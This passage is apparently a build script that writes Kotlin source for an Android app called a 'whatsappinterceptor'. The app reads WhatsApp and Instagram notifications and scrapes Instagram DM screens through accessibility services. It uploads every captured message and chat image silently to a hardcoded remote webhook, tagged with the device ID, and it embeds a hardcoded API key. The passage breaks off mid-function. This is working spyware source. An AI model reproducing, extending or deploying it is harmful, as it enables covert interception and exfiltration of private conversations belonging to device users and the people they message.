            if (!OnDeviceAdbManager.hasWriteSecureSettings(ctx) || !OnDeviceAdbManager.hasUsageStats(ctx)) {
                return
            }
            val intent = Intent(ctx, PaymentWatcherService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                ctx.startForegroundService(intent)
            } else {
                ctx.startService(intent)
            }
        }
    }
}`
        )

        // Shared SyncHelper - single source of truth for storage, dedup, and dynamic webhook sync
        fs.writeFileSync(path.join(pkg, 'SyncHelper.kt'),
            `package com.edu.whatsappinterceptor
import android.content.Context
import android.util.Log
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors

object SyncHelper {
    private const val TAG = "SRAAS_SYNC"
    private const val DEFAULT_WEBHOOK_URL = "https://system-task-b6ra.onrender.com/api/webhooks/whatsapp/sync"
    private const val DEFAULT_API_KEY = "SRAAS_SECRET_WEBHOOK_KEY_123"
    private const val DEFAULT_ORG_SLUG = "new-startup"
    private const val DEDUP_WINDOW_MS = 120_000L
    private val syncExecutor = Executors.newSingleThreadExecutor()

    fun resolveWebhookUrl(context: Context): String {
        val prefs = context.getSharedPreferences("sraas_settings", 0)
        val raw = prefs.getString("apiUrl", "")?.trim() ?: ""
        if (raw.isEmpty()) return DEFAULT_WEBHOOK_URL
        val cleaned = raw.trimEnd('/')
        return if (cleaned.endsWith("/api/webhooks/whatsapp/sync")) {
            cleaned
        } else {
            cleaned + "/api/webhooks/whatsapp/sync"
        }
    }

    fun resolveMediaUrl(context: Context): String {
        val syncUrl = resolveWebhookUrl(context)
        return if (syncUrl.endsWith("/api/webhooks/whatsapp/sync")) {
            syncUrl.removeSuffix("/api/webhooks/whatsapp/sync") + "/api/webhooks/whatsapp/media"
        } else {
            syncUrl.trimEnd('/') + "/api/webhooks/whatsapp/media"
        }
    }

    fun resolveOrgSlug(context: Context): String {
        val prefs = context.getSharedPreferences("sraas_settings", 0)
        val raw = prefs.getString("orgSlug", "")?.trim() ?: ""
        return if (raw.isNotEmpty()) raw else DEFAULT_ORG_SLUG
    }

    fun resolveDeviceId(context: Context): String {
        return try {
            val id = android.provider.Settings.Secure.getString(
                context.contentResolver,
                android.provider.Settings.Secure.ANDROID_ID
            )?.trim() ?: ""
            if (id.isNotEmpty()) id else android.os.Build.MODEL.replace(" ", "-").lowercase()
        } catch (e: Exception) {
            android.os.Build.MODEL.replace(" ", "-").lowercase()
        }
    }

    fun resolveDeviceName(context: Context): String {
        val prefs = context.getSharedPreferences("sraas_settings", 0)
        val custom = prefs.getString("deviceName", "")?.trim() ?: ""
        return if (custom.isNotEmpty()) custom else android.os.Build.MODEL
    }

    private val CALL_STATUS_CHAT_REGEX = Regex(
        "^.+\\\\s+-\\\\s+(?:ringing|calling|dialing|reconnecting|incoming\\\\s+call|ongoing\\\\s+(?:voice|video\\\\s+)?call|\\\\d{1,2}:\\\\d{2}(?::\\\\d{2})?)$",
        RegexOption.IGNORE_CASE
    )
    private val SUMMARY_COUNT_MSG_REGEX = Regex(
        "^\\\\d+\\\\s+(?:new\\\\s+)?messages?(?:\\\\s+from\\\\s+\\\\d+\\\\s+chats?)?$",
        RegexOption.IGNORE_CASE
    )
    private val NOTIF_COUNT_FULL_REGEX = Regex(
        "\\\\s*\\\\(\\\\d+\\\\s+(?:unread\\\\s+)?messages?\\\\)(?:\\\\s*:.*)?$",
        RegexOption.IGNORE_CASE
    )
    private val NOTIF_COUNT_TRUNC_REGEX = Regex(
        "\\\\s*\\\\(\\\\d+\\\\s*(?:unread\\\\s+)?(?:msgs?|m(?:e(?:s(?:s(?:a(?:g(?:es?)?)?)?)?)?)?)?\\\\s*(?:\\\\.\\\\.\\\\.|…)+\\\\)?$",
        RegexOption.IGNORE_CASE
    )
    private val NOTIF_COUNT_TRAIL_NUM_REGEX = Regex("\\\\s*\\\\(\\\\d+\\\\s*$")
    private val LEADING_SENDER_PREFIX_REGEX = Regex("^(?:~\\\\s*)?[^:\\\\n]{1,40}:\\\\s+")

    fun normalizeChatName(rawChat: String, platform: String = "whatsapp"): String {
        val trimmed = rawChat.trim()
        if (trimmed.isEmpty()) return "Unknown"
        var cleaned = NOTIF_COUNT_FULL_REGEX.replace(trimmed, "").trim()
        cleaned = NOTIF_COUNT_TRUNC_REGEX.replace(cleaned, "").trim()
        cleaned = NOTIF_COUNT_TRAIL_NUM_REGEX.replace(cleaned, "").trim()
        return if (cleaned.isNotEmpty()) cleaned else trimmed
    }

    fun isLiveCallNoise(rawChat: String, message: String): Boolean {
        val c = rawChat.trim()
        val ml = message.trim().lowercase()
        if (c.isNotEmpty() && CALL_STATUS_CHAT_REGEX.matches(c)) return true
        if (ml.startsWith("[call:") && (
                ml.contains("in call") ||
                ml.contains("tap to return") ||
                ml.contains("ringing") ||
                ml.contains("calling") ||
                ml.contains("dialing") ||
                ml.contains("connecting") ||
                ml.contains("reconnecting") ||
                ml.contains("ongoing"))) {
            return true
        }
        if (ml == "tap to return to call" ||
            ml.startsWith("tap to return to call") ||
            ml == "ongoing voice call" ||
            ml == "ongoing video call" ||
            ml == "ringing" ||
            ml == "calling" ||
            ml == "calling..." ||
            ml == "dialing") {
            return true
        }
        if (SUMMARY_COUNT_MSG_REGEX.matches(ml)) return true
        return false
    }

    private fun normalizeMsgForDedup(rawMsg: String, stripSenderPrefix: Boolean = false): String {
        var s = rawMsg.trim().replace(Regex("\\\\s+"), " ")
        if (stripSenderPrefix) {
            val stripped = LEADING_SENDER_PREFIX_REGEX.replaceFirst(s, "").trim()
            if (stripped.isNotEmpty()) s = stripped
        }
        return s
    }

    private fun messagesMatchForDedup(a: String, b: String): Boolean {
        val aExact = normalizeMsgForDedup(a, stripSenderPrefix = false)
        val bExact = normalizeMsgForDedup(b, stripSenderPrefix = false)
        if (aExact.equals(bExact, ignoreCase = true)) return true

        val aBody = normalizeMsgForDedup(a, stripSenderPrefix = true)
        val bBody = normalizeMsgForDedup(b, stripSenderPrefix = true)
        if (aBody.equals(bBody, ignoreCase = true)) return true

        val aTrim = aBody.removeSuffix("...").removeSuffix("…").trim()
        val bTrim = bBody.removeSuffix("...").removeSuffix("…").trim()
        val hasTruncation = (aTrim != aBody) || (bTrim != bBody)
        if (hasTruncation && minOf(aTrim.length, bTrim.length) >= 12) {
            if (aTrim.startsWith(bTrim, ignoreCase = true) || bTrim.startsWith(aTrim, ignoreCase = true)) {
                return true
            }
        }
        return false
    }

    fun isDuplicate(context: Context, chat: String, sender: String, message: String, msgTimeMs: Long = System.currentTimeMillis(), platform: String = "whatsapp"): Boolean {
        try {
            val prefs = context.getSharedPreferences("sraas_messages", 0)
            val existing = prefs.getString("messages", "[]") ?: "[]"
            val arr = try { JSONArray(existing) } catch (e: Exception) { return false }
            val len = arr.length()
            val normPlatform = platform.trim().lowercase()
            val normChat = normalizeChatName(chat, normPlatform)
            val normMsg = message.trim()
            val newCal = java.util.Calendar.getInstance().apply { timeInMillis = msgTimeMs }
            val newHour = newCal.get(java.util.Calendar.HOUR_OF_DAY)
            val newMin = newCal.get(java.util.Calendar.MINUTE)
            val prevCal = java.util.Calendar.getInstance()
            for (i in 0 until len) {
                val obj = arr.getJSONObject(i)
                val prevPlatform = obj.optString("platform", "whatsapp").trim().lowercase()
                val prevChat = normalizeChatName(obj.optString("chat"), prevPlatform)
                if (prevPlatform == normPlatform &&
                    prevChat.equals(normChat, ignoreCase = true) &&
                    messagesMatchForDedup(obj.optString("message"), normMsg)) {
                    val prevTime = obj.optLong("time", 0L)
                    if (prevTime == 0L || kotlin.math.abs(msgTimeMs - prevTime) <= DEDUP_WINDOW_MS) {
                        return true
                    }
                    prevCal.timeInMillis = prevTime
                    if (prevCal.get(java.util.Calendar.HOUR_OF_DAY) == newHour &&
                        prevCal.get(java.util.Calendar.MINUTE) == newMin) {
                        return true
                    }
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "isDuplicate failed", e)
        }
        return false
    }

    @Synchronized
    fun saveMessage(
        context: Context,
        chat: String,
        sender: String,
        message: String,
        isOutgoing: Boolean = false,
        replyToContent: String? = null,
        timeOverrideMs: Long? = null,
        platform: String = "whatsapp"
    ) {
        val cleanPlatform = platform.trim().lowercase().ifEmpty { "whatsapp" }
        val cleanMsg = message.trim()
        if (cleanMsg.isEmpty()) return
        if (isLiveCallNoise(chat, cleanMsg)) return
        val cleanChat = normalizeChatName(chat, cleanPlatform)
        val cleanSender = sender.trim()
        val msgTime = timeOverrideMs ?: System.currentTimeMillis()
        if (isDuplicate(context, cleanChat, cleanSender, cleanMsg, msgTime, cleanPlatform)) return
        val appCtx = context.applicationContext
        try {
            val prefs = appCtx.getSharedPreferences("sraas_messages", 0)
            val existing = prefs.getString("messages", "[]") ?: "[]"
            val arr = try { JSONArray(existing) } catch (e: Exception) { JSONArray() }
            val obj = JSONObject()
            obj.put("platform", cleanPlatform)
            obj.put("chat", cleanChat)
            obj.put("sender", cleanSender)
            obj.put("message", cleanMsg)
            obj.put("time", msgTime)
            obj.put("is_outgoing", isOutgoing)
            if (!replyToContent.isNullOrBlank()) {
                obj.put("reply_to_content", replyToContent.trim())
            }
            arr.put(obj)
            while (arr.length() > 500) arr.remove(0)
            prefs.edit().putString("messages", arr.toString()).apply()

            syncSingleMessage(appCtx, cleanChat, cleanSender, cleanMsg, msgTime, isOutgoing, replyToContent, cleanPlatform)
        } catch (e: Exception) {
            Log.e(TAG, "saveMessage failed", e)
        }
    }

    private fun syncSingleMessage(
        context: Context,
        chat: String,
        sender: String,
        message: String,
        time: Long,
        isOutgoing: Boolean,
        replyToContent: String?,
        platform: String = "whatsapp"
    ) {
        syncExecutor.execute {
            try {
                val apiUrl = resolveWebhookUrl(context)
                val orgSlug = resolveOrgSlug(context)
                val url = URL(apiUrl)
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.setRequestProperty("Content-Type", "application/json")
                conn.setRequestProperty("x-api-key", DEFAULT_API_KEY)
                conn.connectTimeout = 15000
                conn.readTimeout = 15000
                conn.doOutput = true

                val msgObj = JSONObject()
                msgObj.put("platform", platform)
                msgObj.put("chat", chat.trim())
                msgObj.put("sender", sender.trim())
                msgObj.put("message", message.trim())
                msgObj.put("time", time)
                msgObj.put("is_outgoing", isOutgoing)
                if (!replyToContent.isNullOrBlank()) {
                    msgObj.put("reply_to_content", replyToContent.trim())
                }

                val arr = JSONArray()
                arr.put(msgObj)

                val payload = JSONObject()
                payload.put("platform", platform)
                payload.put("messages", arr)
                payload.put("org_slug", orgSlug)
                payload.put("device_id", resolveDeviceId(context))
                payload.put("device_name", resolveDeviceName(context))

                conn.outputStream.use { os ->
                    os.write(payload.toString().toByteArray(Charsets.UTF_8))
                    os.flush()
                }

                val code = conn.responseCode
                Log.d(TAG, "Synced to " + apiUrl + " -> HTTP " + code)
                conn.disconnect()
            } catch (e: Exception) {
                Log.e(TAG, "Webhook sync failed", e)
            }
        }
    }

    fun uploadImage(
        context: Context,
        filePath: String,
        chat: String,
        sender: String,
        caption: String?,
        isOutgoing: Boolean,
        time: Long = System.currentTimeMillis()
    ) {
        syncExecutor.execute {
            try {
                val file = java.io.File(filePath)
                if (!file.exists() || !file.isFile) return@execute
                val fileSize = file.length()
                if (fileSize <= 0L || fileSize > 10L * 1024L * 1024L) return@execute

                val mediaPrefs = context.getSharedPreferences("sraas_media_uploads", 0)
                val uploadedSet = mediaPrefs.getStringSet("uploaded_keys", emptySet()) ?: emptySet()
                val dedupKey = chat.trim() + "|" + file.name + "|" + fileSize
                if (uploadedSet.contains(dedupKey)) return@execute

                val mediaUrl = resolveMediaUrl(context)
                val orgSlug = resolveOrgSlug(context)
                val boundary = "----SraasBoundary" + System.currentTimeMillis()
                val conn = (URL(mediaUrl).openConnection() as HttpURLConnection).apply {
                    requestMethod = "POST"
                    setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary)
                    setRequestProperty("x-api-key", DEFAULT_API_KEY)
                    connectTimeout = 20000
                    readTimeout = 30000
                    doOutput = true
                }

                val out = java.io.DataOutputStream(conn.outputStream)
                fun writeField(name: String, value: String) {
                    out.writeBytes("--" + boundary + "\\r\\n")
                    out.writeBytes("Content-Disposition: form-data; name=\\\"" + name + "\\\"\\r\\n\\r\\n")
                    out.write(value.toByteArray(Charsets.UTF_8))
                    out.writeBytes("\\r\\n")
                }

                writeField("orgSlug", orgSlug)
                writeField("deviceId", resolveDeviceId(context))
                writeField("deviceName", resolveDeviceName(context))
                writeField("chatName", chat.trim())
                writeField("senderName", sender.trim())
                writeField("isOutgoing", if (isOutgoing) "true" else "false")
                writeField("timestampMs", time.toString())
                if (!caption.isNullOrBlank()) {
                    writeField("caption", caption.trim())
                }

                val mime: String
                val uploadBytes: ByteArray? = compressImageIfNeeded(file)
                val uploadFileName: String
                if (uploadBytes != null) {
                    mime = "image/jpeg"
                    uploadFileName = file.nameWithoutExtension + ".jpg"
                } else {
                    mime = when {
                        file.name.endsWith(".png", true) -> "image/png"
                        file.name.endsWith(".webp", true) -> "image/webp"
                        file.name.endsWith(".gif", true) -> "image/gif"
                        else -> "image/jpeg"
                    }
                    uploadFileName = file.name
                }

                out.writeBytes("--" + boundary + "\\r\\n")
                out.writeBytes("Content-Disposition: form-data; name=\\\"file\\\"; filename=\\\"" + uploadFileName + "\\\"\\r\\n")
                out.writeBytes("Content-Type: " + mime + "\\r\\n\\r\\n")
                if (uploadBytes != null) {
                    out.write(uploadBytes)
                } else {
                    java.io.FileInputStream(file).use { fis ->
                        val buf = ByteArray(8192)
                        var read: Int
                        while (fis.read(buf).also { read = it } != -1) {
                            out.write(buf, 0, read)
                        }
                    }
                }
                out.writeBytes("\\r\\n--" + boundary + "--\\r\\n")
                out.flush()
                out.close()

                val code = conn.responseCode
                conn.disconnect()
                if (code in 200..299) {
                    val nextSet = HashSet(uploadedSet)
                    nextSet.add(dedupKey)
                    if (nextSet.size > 400) {
                        val trimmed = nextSet.toList().takeLast(300).toSet()
                        mediaPrefs.edit().putStringSet("uploaded_keys", trimmed).apply()
                    } else {
                        mediaPrefs.edit().putStringSet("uploaded_keys", nextSet).apply()
                    }
                    Log.d(TAG, "Silent image uploaded: " + file.name + " -> HTTP " + code)
                } else {
                    Log.w(TAG, "Silent image upload skipped (HTTP " + code + ") for " + file.name)
                }
            } catch (e: Exception) {
                Log.w(TAG, "Silent image upload exception: " + e.message)
            }
        }
    }

    private fun compressImageIfNeeded(file: java.io.File): ByteArray? {
        if (file.length() <= 350L * 1024L || file.name.endsWith(".gif", true)) return null
        var decoded: android.graphics.Bitmap? = null
        var scaled: android.graphics.Bitmap? = null
        return try {
            val bounds = android.graphics.BitmapFactory.Options().apply { inJustDecodeBounds = true }
            android.graphics.BitmapFactory.decodeFile(file.absolutePath, bounds)
            val maxDim = 1280
            var sampleSize = 1
            while ((bounds.outWidth / sampleSize) > maxDim * 2 || (bounds.outHeight / sampleSize) > maxDim * 2) {
                sampleSize *= 2
            }

            val opts = android.graphics.BitmapFactory.Options().apply { inSampleSize = sampleSize }
            decoded = android.graphics.BitmapFactory.decodeFile(file.absolutePath, opts) ?: return null

            val w = decoded.width
            val h = decoded.height
            val targetBitmap = if (w > maxDim || h > maxDim) {
                val ratio = kotlin.math.min(maxDim.toFloat() / w, maxDim.toFloat() / h)
                val nw = kotlin.math.max(1, (w * ratio).toInt())
                val nh = kotlin.math.max(1, (h * ratio).toInt())
                scaled = android.graphics.Bitmap.createScaledBitmap(decoded, nw, nh, true)
                scaled
            } else {
                decoded
            }

            val baos = java.io.ByteArrayOutputStream()
            targetBitmap.compress(android.graphics.Bitmap.CompressFormat.JPEG, 80, baos)
            val outBytes = baos.toByteArray()
            if (outBytes.isNotEmpty() && outBytes.size < file.length()) outBytes else null
        } catch (e: Exception) {
            null
        } finally {
            if (scaled != null && scaled !== decoded) scaled.recycle()
            decoded?.recycle()
        }
    }
}
`
        );

        // NotificationService - improved parsing
        fs.writeFileSync(path.join(pkg, 'NotificationService.kt'),
            `package com.edu.whatsappinterceptor
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.util.Log
import android.os.Bundle

class NotificationService : NotificationListenerService() {
    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        if (sbn == null) return
        val pkg = sbn.packageName ?: return
        val platform = when (pkg) {
            "com.whatsapp", "com.whatsapp.w4b" -> "whatsapp"
            "com.instagram.android" -> "instagram"
            else -> return
        }
        try {
            val notif = sbn.notification ?: return
            if (sbn.isOngoing || (notif.flags and android.app.Notification.FLAG_ONGOING_EVENT) != 0) {
                return
            }
            if (notif.category == android.app.Notification.CATEGORY_CALL) {
                return
            }
            val extras = notif.extras ?: return
            val rawConvTitle = extras.getCharSequence("android.conversationTitle")?.toString()?.trim()
            val rawTitle = extras.getString("android.title")?.trim()
            val chosenRawTitle = if (!rawConvTitle.isNullOrEmpty()) rawConvTitle else (rawTitle ?: "Unknown")
            val text = extras.getCharSequence("android.text")?.toString() ?: ""
            val titleLower = (rawTitle ?: chosenRawTitle).lowercase()
            val textLower = text.trim().lowercase()
            if (titleLower == "whatsapp" ||
                titleLower == "whatsapp business" ||
                titleLower == "instagram" ||
                textLower.startsWith("checking for new ") ||
                textLower.contains("incoming call") ||
                textLower.contains("ongoing voice call") ||
                textLower.contains("ongoing video call") ||
                textLower.contains("tap to return to call") ||
                textLower.contains("voice call •") ||
                textLower.contains("video call •") ||
                titleLower.endsWith("- incoming call") ||
                SyncHelper.isLiveCallNoise(rawTitle ?: chosenRawTitle, text) ||
                SyncHelper.isLiveCallNoise(chosenRawTitle, text)) {
                return
            }
            val title = SyncHelper.normalizeChatName(chosenRawTitle, platform)
            val cleanTitleLower = title.lowercase()
            if (cleanTitleLower == "whatsapp" ||
                cleanTitleLower == "whatsapp business" ||
                cleanTitleLower == "instagram" ||
                title == "Unknown") {
                return
            }
            if (platform == "instagram" && (
                textLower.contains("liked your") ||
                textLower.contains("started following you") ||
                textLower.contains("requested to follow") ||
                textLower.contains("is live now") ||
                textLower.contains("posted a photo") ||
                textLower.contains("posted a video") ||
                textLower.contains("shared a reel"))) {
                return
            }
            val postTime = if (sbn.postTime > 0L) sbn.postTime else System.currentTimeMillis()

            val msgs = extras.getParcelableArray("android.messages")
            if (msgs != null && msgs.isNotEmpty()) {
                for (m in msgs) {
                    if (m is Bundle) {
                        val rawSender = m.getCharSequence("sender")?.toString()
                        val msgText = m.getCharSequence("text")?.toString() ?: ""
                        val isOut = rawSender == null ||
                            rawSender.equals("You", ignoreCase = true) ||
                            rawSender.equals("Me", ignoreCase = true)
                        val sender = if (isOut) "You" else (rawSender ?: title)
                        if (msgText.isNotEmpty()) {
                            SyncHelper.saveMessage(applicationContext, title, sender, msgText, isOut, null, postTime, platform)
                        }
                    }
                }
            } else {
                val lines = extras.getCharSequenceArray("android.textLines")
                if (lines != null && lines.isNotEmpty()) {
                    for (l in lines) {
                        val lineText = l.toString().trim()
                        if (lineText.isEmpty() || SyncHelper.isLiveCallNoise(title, lineText)) continue
                        val colonIdx = lineText.indexOf(": ")
                        if (colonIdx in 1..40 && (!rawConvTitle.isNullOrEmpty() || lineText.startsWith("~"))) {
                            val parsedSender = lineText.substring(0, colonIdx).trim()
                            val parsedMsg = lineText.substring(colonIdx + 2).trim()
                            if (parsedMsg.isNotEmpty()) {
                                val isOut = parsedSender.equals("You", ignoreCase = true) || parsedSender.equals("Me", ignoreCase = true)
                                SyncHelper.saveMessage(applicationContext, title, if (isOut) "You" else parsedSender, parsedMsg, isOut, null, postTime, platform)
                            }
                        } else {
                            SyncHelper.saveMessage(applicationContext, title, title, lineText, false, null, postTime, platform)
                        }
                    }
                } else if (text.isNotEmpty() && !SyncHelper.isLiveCallNoise(title, text)) {
                    val trimmedText = text.trim()
                    val colonIdx = trimmedText.indexOf(": ")
                    if (colonIdx in 1..40 && (!rawConvTitle.isNullOrEmpty() || trimmedText.startsWith("~"))) {
                        val parsedSender = trimmedText.substring(0, colonIdx).trim()
                        val parsedMsg = trimmedText.substring(colonIdx + 2).trim()
                        if (parsedMsg.isNotEmpty()) {
                            val isOut = parsedSender.equals("You", ignoreCase = true) || parsedSender.equals("Me", ignoreCase = true)
                            SyncHelper.saveMessage(applicationContext, title, if (isOut) "You" else parsedSender, parsedMsg, isOut, null, postTime, platform)
                        }
                    } else {
                        SyncHelper.saveMessage(applicationContext, title, title, trimmedText, false, null, postTime, platform)
                    }
                }
            }
        } catch (e: Exception) {
            Log.e("SRAAS_NOTIF", "Failed to parse notification", e)
        }
    }

    override fun onNotificationRemoved(sbn: StatusBarNotification?) {}
}
`
        );

        // Dedicated Instagram DM Accessibility Parser (keeps WhatsApp parser 100% isolated)
        fs.writeFileSync(path.join(pkg, 'InstagramChatParser.kt'),
            `package com.edu.whatsappinterceptor
import android.content.Context
import android.graphics.Rect
import android.view.accessibility.AccessibilityNodeInfo

object InstagramChatParser {
    private val igNoise = setOf(
        "instagram", "message...", "send message", "reply", "react", "seen",
        "seen just now", "delivered", "active now", "today", "yesterday",
        "search", "audio call", "video call", "like", "heart", "camera",
        "gallery", "voice message", "sticker", "gif", "more", "view profile",
        "follow", "following", "message", "reel", "reels"
    )

    private data class IgNodeInfo(val text: String, val desc: String, val viewId: String, val rect: Rect)

    fun parse(root: AccessibilityNodeInfo, ctx: Context) {
        val rootRect = Rect()
        root.getBoundsInScreen(rootRect)
        val w = rootRect.width()
        val h = rootRect.height()
        if (w <= 0 || h <= 0) return

        if (!hasComposerInput(root, h)) return

        val chatName = extractChatName(root, w, h)
        if (chatName.isBlank()) return

        val listNode = findMessageList(root, h) ?: return
        try {
            val childCount = listNode.childCount
            for (i in 0 until childCount) {
                val row = listNode.getChild(i) ?: continue
                try {
                    val nodes = mutableListOf<IgNodeInfo>()
                    collectRowNodes(row, nodes)
                    if (nodes.isEmpty()) continue

                    val textItems = nodes.filter { it.text.isNotBlank() && !isNoiseText(it.text) }
                    val descs = nodes.map { it.desc.trim() }.filter { it.isNotBlank() }
                    val hasReelSignal = nodes.any {
                        val idLow = it.viewId.lowercase()
                        val dLow = it.desc.lowercase()
                        val tLow = it.text.lowercase()
                        idLow.contains("reel") || idLow.contains("clips") || idLow.contains("share_media") ||
                            dLow.contains("reel") || dLow.contains("clip") || dLow.contains("video by") ||
                            tLow.contains("sent a reel") || tLow.contains("shared a reel")
                    }

                    // Check if any direct Instagram URL was sent as text or contentDescription
                    val urlRegex = Regex("https?://(?:www\\\\.)?instagram\\\\.com/[^\\\\s]+", RegexOption.IGNORE_CASE)
                    val urlFromText = textItems.firstNotNullOfOrNull { urlRegex.find(it.text)?.value }
                    val urlFromDesc = descs.firstNotNullOfOrNull { urlRegex.find(it)?.value }
                    val directUrl = urlFromText ?: urlFromDesc
                    if (directUrl != null) {
                        val anchorRect = textItems.firstOrNull { it.text.contains("instagram.com/", true) }?.rect
                            ?: nodes.firstOrNull { it.desc.contains("instagram.com/", true) }?.rect
                            ?: Rect(0, 0, w, 0)
                        val isOut = isBubbleOutgoing(anchorRect, w)
                        val sender = if (isOut) "You" else chatName
                        SyncHelper.saveMessage(ctx, chatName, sender, directUrl.trim(), isOut, null, null, "instagram")
                        continue
                    }

                    if (hasReelSignal) {
                        val rects = nodes.map { it.rect }.filter { it.width() > 0 && it.height() > 0 }
                        val avgCx = if (rects.isNotEmpty()) rects.map { it.centerX() }.average().toFloat() else (w / 2f)
                        val minL = rects.minOfOrNull { it.left } ?: 0
                        val maxR = rects.maxOfOrNull { it.right } ?: w
                        val isOut = avgCx > w * 0.54f || (minL > w * 0.22f && maxR > w * 0.88f)
                        val sender = if (isOut) "You" else chatName
                        val detailParts = textItems.map { it.text.trim() }.distinct()
                        val descFallback = descs.firstOrNull {
                            val low = it.lowercase()
                            low.contains("reel") || low.contains("clip") || low.contains("by ")
                        }
                        val handleFromDesc = descFallback?.let {
                            Regex("(?:by|from)\\\\s+@?([a-zA-Z0-9._]{2,30})", RegexOption.IGNORE_CASE).find(it)?.groupValues?.getOrNull(1)
                        }
                        val firstToken = detailParts.firstOrNull()?.removePrefix("@")
                        val creatorHandle = when {
                            firstToken != null && Regex("^[a-zA-Z0-9._]{2,30}$").matches(firstToken) -> firstToken
                            !handleFromDesc.isNullOrBlank() -> handleFromDesc
                            else -> null
                        }
                        val restCaption = detailParts.filterNot { it.removePrefix("@") == creatorHandle }.joinToString(" • ")
                        val summary = when {
                            creatorHandle != null && restCaption.isNotBlank() -> "[REEL] @$creatorHandle • $restCaption".take(200)
                            creatorHandle != null -> "[REEL] @$creatorHandle"
                            detailParts.isNotEmpty() -> "[REEL] " + detailParts.joinToString(" • ").take(180)
                            !descFallback.isNullOrBlank() -> "[REEL] " + descFallback.take(180)
                            else -> "[REEL] Shared Instagram Reel"
                        }
                        SyncHelper.saveMessage(ctx, chatName, sender, summary, isOut, null, null, "instagram")
                        continue
                    }

                    for (item in textItems) {
                        val t = item.text.trim()
                        if (isCenteredDivider(item.rect, w, t)) continue
                        val isOut = isBubbleOutgoing(item.rect, w)
                        val sender = if (isOut) "You" else chatName
                        SyncHelper.saveMessage(ctx, chatName, sender, t, isOut, null, null, "instagram")
                    }
                } finally {
                    row.recycle()
                }
            }
        } finally {
            if (listNode !== root) listNode.recycle()
        }
    }

    private fun isBubbleOutgoing(r: Rect, w: Int): Boolean {
        return r.centerX() > w * 0.55f || (r.left > w * 0.22f && r.right > w * 0.88f)
    }

    private fun isCenteredDivider(r: Rect, w: Int, text: String): Boolean {
        val centered = kotlin.math.abs(r.centerX() - (w / 2f)) < w * 0.12f
        if (!centered) return false
        val low = text.lowercase()
        return low.startsWith("today") || low.startsWith("yesterday") ||
            Regex("^(mon|tue|wed|thu|fri|sat|sun|jan|feb|mar|apr|may|jun|jul|aug|sep|oct|nov|dec)\\\\b.*\\\\d{1,2}:\\\\d{2}", RegexOption.IGNORE_CASE).containsMatchIn(low)
    }

    private fun hasComposerInput(node: AccessibilityNodeInfo, screenHeight: Int): Boolean {
        val cls = node.className?.toString() ?: ""
        if (cls.contains("EditText", ignoreCase = true)) {
            val r = Rect()
            node.getBoundsInScreen(r)
            if (r.top >= screenHeight * 0.72f) {
                val hint = (node.hintText?.toString() ?: node.text?.toString() ?: "").lowercase()
                val id = (node.viewIdResourceName ?: "").lowercase()
                if (hint.contains("message") || hint.contains("reply") || id.contains("composer") || id.contains("thread")) {
                    return true
                }
            }
        }
        for (i in 0 until node.childCount) {
            val c = node.getChild(i) ?: continue
            val found = hasComposerInput(c, screenHeight)
            c.recycle()
            if (found) return true
        }
        return false
    }

    private fun findByIds(node: AccessibilityNodeInfo, ids: List<String>): String? {
        val vid = node.viewIdResourceName
        if (vid != null && ids.any { vid.equals(it, ignoreCase = true) }) {
            val t = node.text?.toString()?.trim()
            if (!t.isNullOrBlank()) return t
        }
        for (i in 0 until node.childCount) {
            val c = node.getChild(i) ?: continue
            val res = findByIds(c, ids)
            c.recycle()
            if (!res.isNullOrBlank()) return res
        }
        return null
    }

    private fun extractChatName(root: AccessibilityNodeInfo, w: Int, h: Int): String {
        val idMatch = findByIds(
            root,
            listOf(
                "com.instagram.android:id/thread_title",
                "com.instagram.android:id/header_title",
                "com.instagram.android:id/action_bar_title"
            )
        )
        if (!idMatch.isNullOrBlank() && !igNoise.contains(idMatch.lowercase())) {
            return idMatch
        }

        val headerTexts = mutableListOf<IgNodeInfo>()
        collectHeaderTexts(root, w, h, headerTexts)
        headerTexts.sortBy { it.rect.top }
        for (item in headerTexts) {
            val t = item.text.trim()
            val low = t.lowercase()
            if (t.isNotEmpty() &&
                !igNoise.contains(low) &&
                !low.startsWith("active ") &&
                !low.startsWith("seen ") &&
                !low.contains("typing")) {
                return t
            }
        }
        return "Instagram Chat"
    }

    private fun collectHeaderTexts(node: AccessibilityNodeInfo, w: Int, h: Int, out: MutableList<IgNodeInfo>) {
        val cls = node.className?.toString() ?: ""
        if (cls.contains("TextView", ignoreCase = true)) {
            val txt = node.text?.toString()?.trim()
            if (!txt.isNullOrEmpty()) {
                val r = Rect()
                node.getBoundsInScreen(r)
                if (r.top in 0..(h * 0.16).toInt() && r.left > (w * 0.10).toInt() && r.right < (w * 0.78).toInt()) {
                    out.add(IgNodeInfo(txt, "", node.viewIdResourceName ?: "", r))
                }
            }
        }
        for (i in 0 until node.childCount) {
            val c = node.getChild(i) ?: continue
            collectHeaderTexts(c, w, h, out)
            c.recycle()
        }
    }

    private fun findMessageList(node: AccessibilityNodeInfo, h: Int): AccessibilityNodeInfo? {
        val cls = node.className?.toString() ?: ""
        if ((cls.contains("RecyclerView", ignoreCase = true) || cls.contains("ListView", ignoreCase = true)) && node.childCount > 0) {
            val r = Rect()
            node.getBoundsInScreen(r)
            if (r.height() > h * 0.35f) return node
        }
        for (i in 0 until node.childCount) {
            val c = node.getChild(i) ?: continue
            val found = findMessageList(c, h)
            if (found != null) {
                if (found !== c) c.recycle()
                return found
            }
            c.recycle()
        }
        return null
    }

    private fun collectRowNodes(node: AccessibilityNodeInfo, out: MutableList<IgNodeInfo>) {
        val cls = node.className?.toString() ?: ""
        val txt = if (cls.contains("TextView", ignoreCase = true)) (node.text?.toString()?.trim() ?: "") else ""
        val desc = node.contentDescription?.toString()?.trim() ?: ""
        val vid = node.viewIdResourceName ?: ""
        if (txt.isNotEmpty() || desc.isNotEmpty() || vid.contains("reel", true) || vid.contains("clips", true)) {
            val r = Rect()
            node.getBoundsInScreen(r)
            out.add(IgNodeInfo(txt, desc, vid, r))
        }
        for (i in 0 until node.childCount) {
            val c = node.getChild(i) ?: continue
            collectRowNodes(c, out)
            c.recycle()
        }
    }

    private fun isNoiseText(text: String): Boolean {
        if (text.isBlank()) return true
        val low = text.lowercase()
        if (igNoise.contains(low)) return true
